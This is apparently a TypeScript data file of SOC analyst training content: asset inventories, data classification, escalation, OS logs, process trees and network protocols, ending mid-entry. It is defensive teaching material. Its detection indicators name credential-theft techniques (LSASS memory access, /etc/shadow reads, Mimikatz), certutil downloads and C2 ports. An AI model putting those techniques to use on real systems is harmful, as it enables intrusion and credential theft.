// Complete concept definitions for all modules (SOC, CCNA, ITSM, CEH, CyberOPS, VAPT, Enterprise Ops, Blockchain)
// Each topic gets a proper explanation, key points, and visual examples
import { itsmConceptDefinitions } from "./itsmConceptDefinitions";
import { cehConceptDefinitions } from "./deepContent/cehConceptDefinitions";
import { cyberopsConceptDefinitions } from "./deepContent/cyberopsConceptDefinitions";
import { eopsConceptDefinitions } from "./deepContent/eopsConceptDefinitions";
import { vaptConceptDefinitions } from "./deepContent/vaptConceptDefinitions";
import { blockchainConceptDefinitions } from "./deepContent/blockchainConceptDefinitions";
import { ccnaMissingConcepts } from "./deepContent/ccnaMissingConcepts";
import { ccnaConceptsFundamentals } from "./deepContent/ccnaConceptsFundamentals";
import { ccnaConceptsAdvanced } from "./deepContent/ccnaConceptsAdvanced";

export interface ConceptDefinition {
  topic: string;
  definition: string;
  keyPoints: string[];
  visualExample?: {
    type: 'diagram' | 'list' | 'comparison' | 'flow' | 'ascii-soc' | 'matrix';
    title: string;
    items: string[];
  };
  realWorldExample: string;
  whyItMatters: string;
  // 5W1H Deep-Dive Framework
  fiveW1H?: {
    what: string;
    why: string;
    who: string;
    when: string;
    where: string;
    how: string;
  };
  // Framework mappings
  frameworks?: {
    name: string;
    reference: string;
  }[];
  // Cross-domain integration
  domainIntegration?: {
    soc?: string;
    grc?: string;
    dataSecurity?: string;
    iam?: string;
    ai?: string;
  };
  // Operational context - makes learner feel like employee
  operationalContext?: {
    shiftRelevance: string;
    analystAction: string;
    escalationTrigger?: string;
  };
}

export const conceptDefinitions: Record<number, ConceptDefinition[]> = {
  // Module 1: Companies, Data & SOC
  1: [
    {
      topic: "What is a company's IT infrastructure?",
      definition: "As a SOC analyst, you're protecting the company's complete digital ecosystem—every server, workstation, network device, and cloud service. When an alert fires, you need to instantly understand what asset is at risk and its business importance.",
      keyPoints: [
        "Critical assets: Domain controllers, database servers, backup systems",
        "High-value targets: Email servers, file shares, ERP systems",
        "Endpoints: User workstations, laptops, mobile devices",
        "Network infrastructure: Firewalls, routers, VPN gateways",
        "Cloud resources: AWS/Azure VMs, SaaS applications, storage buckets"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'SOC Asset Visibility Dashboard',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  ASSET INVENTORY        │ Status │ Risk │ Last Seen        │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  DC01 (Domain Ctrl)     │ 🟢 UP  │ CRIT │ 2 sec ago        │',
          '│  SQLPROD01 (Database)   │ 🟢 UP  │ HIGH │ 5 sec ago        │',
          '│  WORKSTATION-015        │ 🔴 ISOL│ HIGH │ Alert pending    │',
          '│  FW-EDGE-01 (Firewall)  │ 🟢 UP  │ CRIT │ 1 sec ago        │',
          '│  BACKUP-SRV-01          │ 🟢 UP  │ HIGH │ 10 sec ago       │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "Alert fires on WORKSTATION-015. Within 30 seconds, you check the asset inventory: it belongs to Finance dept, handles payment processing, and connects to SQLPROD01. This context immediately elevates the priority—potential access to financial data.",
      whyItMatters: "Your first question on any alert: 'What is this asset and what can it access?' Infrastructure knowledge turns a generic alert into actionable intelligence.",
      frameworks: [
        { name: "NIST CSF", reference: "ID.AM - Asset Management" },
        { name: "ISO 27001", reference: "A.8 - Asset Management" },
        { name: "CIS Controls", reference: "Control 1 - Hardware Inventory" }
      ],
      domainIntegration: {
        soc: "Asset criticality drives alert priority and SLA timers",
        grc: "Asset registers required for compliance audits (ISO 27001 A.8)",
        dataSecurity: "Crown jewels mapping shows which assets hold sensitive data",
        iam: "Asset ownership determines who to contact during incidents"
      },
      operationalContext: {
        shiftRelevance: "Asset dashboard is your first stop when triaging any alert",
        analystAction: "Identify asset criticality → Check data classification → Assess blast radius",
        escalationTrigger: "Critical asset compromise = immediate L2 escalation"
      }
    },
    {
      topic: "Types of business data and their value",
      definition: "Every alert you investigate potentially involves company data. Understanding data classification instantly tells you: How bad could this be? What compliance obligations kick in? Who needs to be notified?",
      keyPoints: [
        "PII: Personal data triggering DPDP Act 72-hour notification",
        "Financial: Payment data under PCI-DSS, RBI guidelines",
        "Healthcare: Patient records with strict retention requirements",
        "IP: Trade secrets, source code—existential business risk",
        "Credentials: Passwords, keys—enable further compromise"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Data Exposure Risk Panel',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  DATA CLASSIFICATION         │ Records │ Exposure Risk     │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  🔴 RESTRICTED               │         │                   │',
          '│    Customer PII              │ 45,000  │ DPDP 72h trigger  │',
          '│    Payment Card Data         │ 12,000  │ PCI-DSS breach    │',
          '│  🟠 CONFIDENTIAL             │         │                   │',
          '│    Employee Records          │ 2,500   │ Internal HR       │',
          '│    Source Code               │ --      │ IP Theft risk     │',
          '│  🟡 INTERNAL                 │         │                   │',
          '│    Business Documents        │ 150K    │ Competitive risk  │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "DLP alert: User downloading bulk records from customer database. You check classification—45,000 PII records. This isn't just an alert; it's a potential DPDP Act violation requiring legal notification within 72 hours if confirmed.",
      whyItMatters: "Data classification determines incident severity. Same exfiltration behavior—marketing PDFs vs customer PII—completely different response urgency and legal obligations.",
      frameworks: [
        { name: "DPDP Act 2023", reference: "Section 8 - Breach Notification" },
        { name: "ISO 27001", reference: "A.8.2 - Information Classification" },
        { name: "PCI-DSS", reference: "Requirement 3 - Protect Stored Data" },
        { name: "NIST CSF", reference: "ID.AM-5 - Resources Prioritized" }
      ],
      domainIntegration: {
        soc: "Data at risk determines alert priority and response playbook",
        grc: "Breach reporting timelines: CERT-In 6h, DPDP 72h, PCI immediate",
        dataSecurity: "DLP policies monitor classified data movement",
        iam: "Data access requires role-based permissions verification"
      },
      operationalContext: {
        shiftRelevance: "Check data classification on every confirmed incident",
        analystAction: "Identify data type → Check compliance triggers → Document scope",
        escalationTrigger: "Any PII or payment data = mandatory legal/compliance notification"
      }
    },
    {
      topic: "Introduction to the SOC concept",
      definition: "This is your operations center. Right now, you're sitting at a console watching live feeds from every security tool in the company. Alerts stream in, SLA timers tick, and your decisions protect thousands of employees and customers.",
      keyPoints: [
        "24/7/365 operations—threats don't respect business hours",
        "Centralized visibility across all security tools",
        "Alert triage: distinguish real threats from noise",
        "Incident response: contain, eradicate, recover",
        "Documentation: every action creates audit trail"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'SOC Operations Dashboard',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  SOC STATUS                   Shift: Day │ Analyst: You    │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  🔴 CRITICAL ALERTS:  2       │ SLA: 15 min remaining      │',
          '│  🟠 HIGH ALERTS:      5       │ SLA: 28 min remaining      │',
          '│  🟡 MEDIUM ALERTS:    12      │ SLA: 1h 45m remaining      │',
          '│  🟢 LOW ALERTS:       34      │ SLA: 4h remaining          │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  MTTD: 4.2 min │ MTTR: 18 min │ SLA Compliance: 98.2%      │',
          '│  Open Incidents: 1   │ Pending Escalations: 0             │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "08:00 shift start. You inherit 2 critical alerts from night shift—PowerShell execution on finance workstation. SLA timer shows 15 minutes remaining. Night shift notes indicate possible lateral movement. Your move.",
      whyItMatters: "This dashboard is your reality. Every metric matters—SLA breaches affect the team, missed detections have consequences. Your decisions directly impact company security posture.",
      frameworks: [
        { name: "NIST CSF", reference: "DE.AE - Anomalies and Events" },
        { name: "ISO 27001", reference: "A.16 - Incident Management" },
        { name: "MITRE ATT&CK", reference: "Used for threat classification" },
        { name: "CERT-In 2022", reference: "6-hour reporting requirement" }
      ],
      domainIntegration: {
        soc: "Central hub integrating all security domains",
        grc: "Compliance dashboard tracks reporting deadlines",
        dataSecurity: "DLP alerts feed into SOC queue",
        iam: "Identity anomalies trigger SOC investigation",
        ai: "ML-based alert scoring reduces analyst fatigue"
      },
      operationalContext: {
        shiftRelevance: "Dashboard is your primary interface every shift",
        analystAction: "Monitor queue → Triage by severity/SLA → Investigate → Respond",
        escalationTrigger: "Critical SLA approaching + complex attack = escalate immediately"
      }
    },
    {
      topic: "SOC team roles and responsibilities",
      definition: "You're part of a team. L1 analysts triage and escalate, L2 investigates and contains, L3 hunts and develops detections. Knowing when to escalate—and when not to—is a critical skill.",
      keyPoints: [
        "L1 (You): First response, 100+ alerts/day, triage decisions",
        "L2: Deep investigation, incident handling, 10-20 cases/day",
        "L3: Threat hunting, malware analysis, detection engineering",
        "SOC Manager: Escalation point, stakeholder communication",
        "Know your boundaries: escalate complex, don't sit on critical"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Escalation Matrix',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  ESCALATION DECISION TREE                                  │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  Alert Severity   │ Your Action           │ Escalate When  │',
          '│  ─────────────────────────────────────────────────────────  │',
          '│  🔴 CRITICAL      │ Immediate triage      │ Always notify  │',
          '│  🟠 HIGH          │ Triage within SLA     │ If confirmed   │',
          '│  🟡 MEDIUM        │ Queue-based           │ If complex     │',
          '│  🟢 LOW           │ Batch processing      │ If pattern     │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  ⚠️ ESCALATE IF: Unknown malware, lateral movement,        │',
          '│     data exfil, executive asset, or you need help          │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "PowerShell alert on WORKSTATION-015. You confirm suspicious parent process (Word.exe → cmd.exe → powershell.exe). This is beyond standard triage—potential attack chain. You escalate to L2 with your findings, not waiting to 'figure it out yourself.'",
      whyItMatters: "Escalating appropriately isn't weakness—it's professionalism. Sitting on a critical alert to 'learn more' while attackers move laterally is a career-ending mistake.",
      frameworks: [
        { name: "NIST SP 800-61", reference: "Incident Response Team Roles" },
        { name: "ISO 27001", reference: "A.6 - Organization of Information Security" }
      ],
      domainIntegration: {
        soc: "Tiered structure enables scalable 24/7 coverage",
        grc: "Escalation procedures documented for audit evidence",
        iam: "Role-based access—L1 can't make L3 changes"
      },
      operationalContext: {
        shiftRelevance: "Your L2 is your safety net—use them appropriately",
        analystAction: "Triage → Document findings → Escalate with context if needed",
        escalationTrigger: "Confirmed threat, complex attack, approaching SLA, or uncertainty"
      }
    },
    {
      topic: "Basic governance and compliance awareness",
      definition: "When you confirm a data breach, a compliance clock starts ticking. CERT-In: 6 hours. DPDP Act: 72 hours. Missing these deadlines has legal consequences for the company—and your documentation is the evidence.",
      keyPoints: [
        "CERT-In 2022: 6-hour mandatory reporting for cyber incidents",
        "DPDP Act 2023: 72-hour breach notification to Data Protection Board",
        "IT Act 2000: Legal framework for computer crimes in India",
        "RBI Guidelines: Financial sector specific requirements",
        "Your documentation = legal evidence in audits and court"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Compliance Timer Dashboard',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  COMPLIANCE DEADLINES                    INC-2024-0042     │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  ⏱️ CERT-In 6-Hour Report                                   │',
          '│     Status: ACTIVE        Deadline: 14:32 IST              │',
          '│     Time Remaining: 4h 12m ████████░░░░░░░░                │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  ⏱️ DPDP 72-Hour Notification                               │',
          '│     Status: PENDING       Deadline: Tomorrow 08:32 IST     │',
          '│     Time Remaining: 68h 12m ██░░░░░░░░░░░░░░               │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  📋 Required: Incident summary, affected data count,       │',
          '│      containment actions, remediation timeline             │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "Confirmed breach at 08:32. CERT-In clock starts NOW. You have until 14:32 to file initial report. Legal team needs your incident summary, scope assessment, and containment status. Every minute of documentation matters.",
      whyItMatters: "This isn't bureaucracy—it's law. Your accurate, timestamped notes become the official record. Sloppy documentation = compliance failure = regulatory penalties.",
      frameworks: [
        { name: "CERT-In 2022", reference: "Directions under IT Act - 6hr reporting" },
        { name: "DPDP Act 2023", reference: "Section 8 - 72hr breach notification" },
        { name: "IT Act 2000", reference: "Sections 43, 66, 72A" },
        { name: "ISO 27001", reference: "A.18 - Compliance" }
      ],
      domainIntegration: {
        soc: "SOC documentation feeds compliance reporting",
        grc: "Compliance team uses your incident data for regulatory filings",
        dataSecurity: "Data classification determines which regulations apply",
        iam: "Access logs prove who touched what data"
      },
      operationalContext: {
        shiftRelevance: "Compliance timers may start during your shift",
        analystAction: "Confirm breach → Check data type → Identify regulations → Start timer",
        escalationTrigger: "Any confirmed data breach = immediate legal/compliance notification"
      }
    }
  ],

  // Module 2: Computers, Servers & OS
  2: [
    {
      topic: "Computer hardware fundamentals",
      definition: "Every alert you investigate involves hardware—servers, workstations, network devices. When an endpoint is compromised, you need to know: Is this a high-value server or a test machine? Does it have access to sensitive data?",
      keyPoints: [
        "CPU: High usage = cryptomining indicator; check process list",
        "RAM: Running malware lives here; memory forensics reveals secrets",
        "Storage: Ransomware target; check for mass file modifications",
        "Network: Entry/exit point; lateral movement requires network",
        "USB: Removable media = malware vector; policy violations"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Endpoint Health Monitor',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  WORKSTATION-015 │ Finance Dept │ Owner: john.doe          │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  Component   │ Status  │ Alert                             │',
          '│  ─────────────────────────────────────────────────────────  │',
          '│  CPU         │ 98% 🔴  │ Potential cryptomining detected   │',
          '│  Memory      │ 4.2 GB  │ Suspicious process in memory      │',
          '│  Disk I/O    │ HIGH 🟠 │ Unusual write activity            │',
          '│  Network     │ ACTIVE  │ Outbound to unknown IP            │',
          '│  USB         │ BLOCKED │ Removable media policy            │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "Alert: CPU at 98% on WORKSTATION-015 during non-business hours. You check—no legitimate process should be maxing CPU at 2 AM. Memory analysis reveals crypto miner. Asset belongs to finance—potential access to payment systems.",
      whyItMatters: "Hardware indicators tell the story. CPU spike + network activity + disk writes = active compromise. Knowing what's normal for each asset type helps you spot what's not.",
      frameworks: [
        { name: "NIST CSF", reference: "ID.AM-1 - Physical Devices Inventoried" },
        { name: "CIS Controls", reference: "Control 1 - Hardware Asset Inventory" },
        { name: "ISO 27001", reference: "A.8.1 - Asset Inventory" }
      ],
      domainIntegration: {
        soc: "EDR provides real-time hardware health and alerts",
        dataSecurity: "DLP monitors USB and removable storage",
        iam: "Device trust level affects access decisions"
      },
      operationalContext: {
        shiftRelevance: "Hardware anomalies often first sign of compromise",
        analystAction: "Check CPU/memory → Review processes → Correlate network → Assess impact",
        escalationTrigger: "Critical asset hardware anomaly + network activity"
      }
    },
    {
      topic: "What is an operating system?",
      definition: "The OS generates the logs you analyze every shift. Authentication events, process execution, file access—it all flows from Windows Event Log or Linux syslog. Master the OS, master the logs.",
      keyPoints: [
        "Authentication: OS logs every login attempt (success/failure)",
        "Authorization: OS enforces who can access what",
        "Process management: Every execution is logged",
        "File system: Access attempts generate audit events",
        "Network stack: Connections logged for forensics"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'OS Event Flow to SIEM',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  WINDOWS HOST                          │ SIEM CORRELATION   │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  User Login ──────────────────────────→ Event ID 4624       │',
          '│  Failed Login ─────────────────────────→ Event ID 4625      │',
          '│  Process Start ────────────────────────→ Event ID 4688      │',
          '│  PowerShell Exec ──────────────────────→ Event ID 4104      │',
          '│  File Access ──────────────────────────→ Event ID 4663      │',
          '│  Account Created ──────────────────────→ Event ID 4720      │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  💡 These events are your investigation evidence            │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "Investigating a potential breach: You pull Event ID 4624 (successful login) followed by 4688 (process creation) showing cmd.exe spawn from Word.exe. The OS logged every step of the attack chain—you just need to read it.",
      whyItMatters: "Your investigation power comes from OS logs. Know the critical Event IDs, know where Linux logs live, and you can reconstruct any attack timeline.",
      frameworks: [
        { name: "NIST CSF", reference: "DE.CM-7 - Monitoring for Unauthorized Activity" },
        { name: "CIS Controls", reference: "Control 8 - Audit Log Management" },
        { name: "MITRE ATT&CK", reference: "Data Sources: Process, Authentication" }
      ],
      domainIntegration: {
        soc: "OS logs are primary data source for SIEM alerts",
        iam: "Authentication logs prove identity actions",
        ai: "ML baselines normal OS behavior to detect anomalies"
      },
      operationalContext: {
        shiftRelevance: "Every investigation starts with OS logs",
        analystAction: "Identify key events → Build timeline → Correlate across hosts",
        escalationTrigger: "Suspicious process chain or privilege escalation events"
      }
    },
    {
      topic: "Windows vs Linux basics",
      definition: "Most companies run both. Windows dominates endpoints and AD; Linux runs servers and cloud. Different attack techniques, different logs, different indicators—you need both.",
      keyPoints: [
        "Windows: Event Viewer, Event IDs, PowerShell logging, Registry",
        "Linux: /var/log/*, syslog, bash history, cron jobs",
        "Windows attacks: PowerShell, WMI, Mimikatz, PsExec",
        "Linux attacks: Cronjob persistence, SSH keys, webshells",
        "Cloud: Often Linux containers—same log sources"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Platform Attack Signatures',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  WINDOWS INDICATORS          │ LINUX INDICATORS            │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  Event 4625: Failed login    │ "Failed password" auth.log  │',
          '│  Event 4688: Process create  │ auditd execve records       │',
          '│  PowerShell encoded command  │ Base64 in bash history      │',
          '│  Scheduled Task creation     │ Crontab modification        │',
          '│  Registry Run key            │ .bashrc or systemd service  │',
          '│  LSASS memory access         │ /etc/shadow read attempt    │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  🎯 Same attack goals, different technical indicators      │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "Brute force attack: On Windows you see Event ID 4625 (failed login) x 500 in 10 minutes. On the Linux jump server, same attack shows as 'Failed password for user admin from 185.220.100.243' repeated in auth.log.",
      whyItMatters: "Attackers don't care what OS runs—they exploit whatever's vulnerable. You need to recognize attack patterns on both platforms or you'll miss half the threats.",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "Platform-specific techniques (Windows/Linux)" },
        { name: "CIS Benchmarks", reference: "Windows & Linux hardening guides" }
      ],
      domainIntegration: {
        soc: "SIEM normalizes both Windows events and syslog",
        iam: "AD (Windows) and LDAP (Linux) authentication correlation"
      },
      operationalContext: {
        shiftRelevance: "Alerts come from both platforms—be ready for either",
        analystAction: "Identify OS → Use correct log sources → Apply right detection logic",
        escalationTrigger: "Attack spanning both Windows and Linux = coordinated threat"
      }
    },
    {
      topic: "Processes, services, and applications",
      definition: "Process trees tell the attack story. Word.exe spawning cmd.exe spawning PowerShell? That's not document editing—that's a macro-based attack. Know your process relationships.",
      keyPoints: [
        "Parent-child: Normal processes have expected parents",
        "Location: svchost.exe should be in System32, not Temp",
        "Arguments: Encoded commands, suspicious flags are red flags",
        "Services: Auto-start programs—attackers love persistence here",
        "Process hollowing: Legitimate name, malicious code inside"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Suspicious vs Normal Process Trees',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  🟢 NORMAL PROCESS TREE      │ 🔴 SUSPICIOUS PROCESS TREE   │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  explorer.exe               │ winword.exe                  │',
          '│  └── chrome.exe             │ └── cmd.exe ⚠️               │',
          '│      └── chrome.exe         │     └── powershell.exe ⚠️   │',
          '│          (child tabs)       │         └── certutil.exe ⚠️ │',
          '│                             │             (downloading)    │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  ✓ Browser spawns tabs      │ ✗ Word spawning shells =     │',
          '│  ✓ Expected hierarchy       │   MACRO ATTACK in progress   │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "EDR alert: powershell.exe with parent cmd.exe with parent WINWORD.EXE. You don't need more context—this is a document-based attack executing right now. Isolate the endpoint, contain the threat.",
      whyItMatters: "Process trees are your fastest triage tool. One glance at parent-child relationships tells you: false positive or real attack? Normal IT activity or malicious execution?",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "T1059 - Command & Scripting Interpreter" },
        { name: "MITRE ATT&CK", reference: "T1055 - Process Injection" }
      ],
      domainIntegration: {
        soc: "EDR provides process trees in alert context",
        ai: "ML baselines normal process relationships"
      },
      operationalContext: {
        shiftRelevance: "Process tree analysis is daily triage work",
        analystAction: "Check parent → Verify location → Review arguments → Decide action",
        escalationTrigger: "Confirmed malicious execution chain"
      }
    },
    {
      topic: "Understanding assets in security context",
      definition: "Not all alerts are equal. A suspicious login on the Domain Controller demands immediate action. The same alert on a test VM can wait. Asset context determines your response priority.",
      keyPoints: [
        "Critical: Domain Controllers, databases with PII, backup systems",
        "High: Email servers, file shares, production web servers",
        "Medium: Standard workstations, development servers",
        "Low: Test environments, guest networks, sandboxes",
        "Crown jewels: If compromised, business fails (protect above all)"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Asset Criticality Decision Matrix',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  ALERT PRIORITY = THREAT SEVERITY × ASSET CRITICALITY      │',
          '├─────────────────────────────────────────────────────────────┤',
          '│                    │ 🟢 LOW  │ 🟡 MED  │ 🟠 HIGH │ 🔴 CRIT  │',
          '│  ─────────────────────────────────────────────────────────  │',
          '│  🟢 Low threat     │ Queue   │ Queue   │ Today   │ Now     │',
          '│  🟡 Med threat     │ Queue   │ Today   │ Now     │ NOW     │',
          '│  🟠 High threat    │ Today   │ Now     │ NOW     │ ESCALATE│',
          '│  🔴 Critical threat│ Now     │ NOW     │ ESCALATE│ ESCALATE│',
          '├─────────────────────────────────────────────────────────────┤',
          '│  Your SLA and response urgency depends on this matrix      │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "Two identical alerts: suspicious outbound connection. One from SQLPROD-01 (customer database)—drop everything, investigate now. One from DEV-SANDBOX-03—it's in your queue, but finish the critical alert first.",
      whyItMatters: "Asset criticality is your triage multiplier. A low-severity alert on a critical asset might be more urgent than a high-severity alert on a test machine.",
      frameworks: [
        { name: "NIST CSF", reference: "ID.AM - Asset Management" },
        { name: "ISO 27001", reference: "A.8.1 - Responsibility for Assets" },
        { name: "COBIT", reference: "APO02 - Managed Strategy" }
      ],
      domainIntegration: {
        soc: "Asset criticality integrated into SIEM alert scoring",
        grc: "Asset inventory required for compliance audits",
        dataSecurity: "Data classification linked to asset hosting it"
      },
      operationalContext: {
        shiftRelevance: "First thing to check on any alert: what asset is affected?",
        analystAction: "Identify asset → Check criticality → Apply priority matrix → Respond",
        escalationTrigger: "Any confirmed threat on critical asset"
      }
    }
  ],

  // Module 3: Networking (SOC View)
  3: [
    {
      topic: "What is a network?",
      definition: "The network is your battlefield. Every attack traverses it—initial access, lateral movement, data exfiltration. Firewall logs, netflow data, DNS queries—these reveal attack paths you can't see at the endpoint.",
      keyPoints: [
        "Perimeter: Internet boundary, firewall logs show all in/out",
        "Internal: East-west traffic between systems (lateral movement)",
        "DMZ: Semi-trusted zone for public-facing services",
        "Segmentation: Controls that limit attacker movement",
        "Visibility: You can only defend what you can see"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Network Zones & Attack Paths',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│                    INTERNET (UNTRUSTED)                    │',
          '│                           ▼                                │',
          '│  ┌─────────────── PERIMETER FIREWALL ─────────────────┐    │',
          '│  │   📋 All inbound/outbound traffic logged here      │    │',
          '│  └────────────────────────────────────────────────────┘    │',
          '│                           ▼                                │',
          '│  ┌─── DMZ ───┐    ┌─── INTERNAL ───┐   ┌─── CRITICAL ──┐  │',
          '│  │ Web, Mail │ ─→ │  Workstations  │ ─→│ DC, Database  │  │',
          '│  │ VPN GW    │    │  File shares   │   │ Backup        │  │',
          '│  └───────────┘    └────────────────┘   └───────────────┘  │',
          '│        ⚠️ Attacker goal: Reach CRITICAL from entry point  │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "Phishing email compromises a workstation in Internal zone. Attacker tries to reach SQLPROD in Critical zone. Segmentation blocks direct access, forcing SMB attempts you detect as lateral movement. Network architecture bought you detection time.",
      whyItMatters: "When you see an alert, immediately think: where is this in the network? What can the attacker reach from there? What's the shortest path to crown jewels?",
      frameworks: [
        { name: "NIST CSF", reference: "PR.AC-5 - Network Integrity Protection" },
        { name: "Zero Trust", reference: "Micro-segmentation principles" },
        { name: "CIS Controls", reference: "Control 12 - Network Infrastructure" }
      ],
      domainIntegration: {
        soc: "Network logs show attacker movement between zones",
        dataSecurity: "Sensitive data zones require extra monitoring",
        iam: "Network access depends on identity and device trust"
      },
      operationalContext: {
        shiftRelevance: "Network context required for every investigation",
        analystAction: "Identify zone → Check allowed paths → Detect anomalous traffic",
        escalationTrigger: "Traffic reaching critical zone from compromised source"
      }
    },
    {
      topic: "IP addresses as digital identity",
      definition: "Every alert contains IPs. Internal IP tells you which asset. External IP tells you threat intel match. Geographic location reveals impossible travel. Master IP analysis and you can trace any attack.",
      keyPoints: [
        "Private: 10.x, 172.16-31.x, 192.168.x = internal (your network)",
        "Public: Everything else = external (internet)",
        "Threat intel: Check external IPs against IOC databases",
        "Geo-location: Connections from unexpected countries = suspicious",
        "Correlation: IP + timestamp + user = complete picture"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'IP Intelligence Panel',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  CONNECTION ANALYSIS                                       │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  Source: 10.0.1.22          │ INTERNAL │ WORKSTATION-015   │',
          '│  Dest:   185.220.100.243    │ EXTERNAL │ TOR EXIT NODE 🔴  │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  THREAT INTEL MATCH:                                       │',
          '│  ✗ Known C2 server (Cobalt Strike)                         │',
          '│  ✗ Associated with ransomware campaigns                    │',
          '│  ✗ Country: RU (no business relationship)                  │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  🔴 VERDICT: Active C2 communication - ISOLATE IMMEDIATELY │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "Alert: Outbound connection from 10.0.1.22 to 185.220.100.243. You check threat intel—known Cobalt Strike C2. Check geo—Russia, no business there. Check internal—Finance workstation. This is active compromise requiring immediate isolation.",
      whyItMatters: "IP analysis is your investigation starting point. Internal IP = your affected asset. External IP = threat intel lookup. The combination tells you exactly what you're dealing with.",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "TA0011 - Command and Control" },
        { name: "NIST CSF", reference: "DE.CM-1 - Network Monitoring" }
      ],
      domainIntegration: {
        soc: "SIEM enriches IPs with threat intel automatically",
        grc: "IP logs provide audit trail for compliance",
        ai: "ML detects anomalous IP connection patterns"
      },
      operationalContext: {
        shiftRelevance: "Every alert investigation involves IP analysis",
        analystAction: "Identify IPs → Check internal/external → Threat intel lookup → Geo check",
        escalationTrigger: "Confirmed C2 communication or known malicious IP"
      }
    },
    {
      topic: "Common protocols (TCP, UDP, HTTP, DNS)",
      definition: "Port 443 is normal web traffic. Port 4444 outbound? That's Metasploit default. DNS queries to suspicious domains? Data exfiltration. Protocol knowledge reveals attack techniques hiding in plain sight.",
      keyPoints: [
        "HTTP/S (80/443): Web traffic—normal but check destinations",
        "DNS (53): Name resolution—tunneling abuses this",
        "SMB (445): File sharing—lateral movement favorite",
        "RDP (3389): Remote desktop—ransomware entry point",
        "Suspicious: 4444, 8080, high ports outbound"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Protocol Risk Assessment',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  PORT/PROTOCOL      │ NORMAL USE        │ ATTACK ABUSE     │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  443 (HTTPS)        │ Web browsing      │ C2 over TLS      │',
          '│  53 (DNS)           │ Name resolution   │ DNS tunneling    │',
          '│  445 (SMB)          │ File sharing      │ Lateral movement │',
          '│  3389 (RDP)         │ Remote admin      │ Ransomware entry │',
          '│  22 (SSH)           │ Linux admin       │ Brute force      │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  🔴 SUSPICIOUS OUTBOUND                                     │',
          '│  4444, 5555, 8888   │ Not standard      │ Default C2 ports │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "Firewall log: WORKSTATION-015 connecting outbound on port 4444. That's Metasploit's default port. Even if traffic is encrypted, the port choice alone is a massive red flag. Investigate immediately.",
      whyItMatters: "Attackers hide in legitimate protocols (DNS, HTTPS) but often make mistakes with ports. Know the normal ports, and abnormal ones jump out immediately.",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "T1071 - Application Layer Protocol" },
        { name: "MITRE ATT&CK", reference: "T1572 - Protocol Tunneling" }
      ],
      domainIntegration: {
        soc: "Firewall logs show all protocol/port combinations",
        dataSecurity: "DLP inspects protocols for data in transit",
        ai: "ML detects protocol anomalies and tunneling"
      },
      operationalContext: {
        shiftRelevance: "Protocol analysis is core network investigation skill",
        analystAction: "Check port → Verify expected protocol → Analyze payload/behavior",
        escalationTrigger: "Non-standard ports outbound or protocol abuse detected"
      }
    },
    {
      topic: "Normal vs abnormal traffic patterns",
